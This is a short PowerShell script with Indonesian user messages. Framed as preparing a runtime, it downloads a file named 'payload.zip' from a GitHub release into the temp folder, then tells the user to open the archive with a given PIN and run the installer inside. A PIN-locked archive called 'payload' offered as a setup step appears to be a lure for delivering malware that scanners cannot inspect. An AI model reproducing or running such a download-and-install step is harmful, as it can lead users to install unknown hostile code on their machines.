$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-38.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/oykos-development-hub/peroxy-38/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
